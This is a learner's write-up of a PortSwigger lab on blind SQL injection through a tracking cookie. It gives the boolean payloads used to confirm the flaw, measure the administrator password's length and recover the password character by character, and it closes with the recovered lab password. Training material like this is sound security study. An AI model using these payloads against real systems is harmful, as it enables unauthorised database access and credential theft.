# Blind SQL injection (portswigger lab)

in this lab injection is in TrackingId cookie. response does not show data, only "Welcome back!" message comes when condition is true. so we ask yes/no questions.

first confirm injection:
- TrackingId value + `' AND '1'='1` -> Welcome back! shown (true)
- `' AND '1'='2` -> no Welcome back (false)

![[../assets/Pasted image 20261217212241.png]]
![[../assets/Pasted image 20261217212317.png]]

then check users table exists and administrator user exists:
- `' AND (SELECT 'a' FROM users LIMIT 1)='a` -> true
- `' AND (SELECT 'a' FROM users WHERE username='administrator')='a` -> true

![[../assets/Pasted image 20261217212619.png]]
![[../assets/Pasted image 20261217213049.png]]

## find password length

```
xyz' AND (
  SELECT 'a'
  FROM users
  WHERE username='administrator'
  AND LENGTH(password)>1
)='a
```

keep increasing number. LENGTH(password)>19 true, >20 false. so password length is 20.

![[../assets/Pasted image 20261217213552.png]]
![[../assets/Pasted image 20261217213642.png]]

## extract character by character

SUBSTRING(string, starting_position, length)
- `SUBSTRING(password,1,1)` extracts the first character.
- `FROM users` gets the data from the users table.
- `WHERE username='administrator'` selects the administrator account.
- `='a'` checks whether the first character is `a`.

tried in burp intruder, response length changes when character is correct (Welcome back comes). cluster bomb attack with position and character as two payloads.

![[../assets/Pasted image 20261217215345.png]]
![[../assets/Pasted image 20261217220213.png]]

finally wrote python script script1.py, it extracted all 20 characters position by position: v m g b q f 9 z u g y m w j 7 f n 0 t 9

![[../assets/Pasted image 20261217225045.png]]
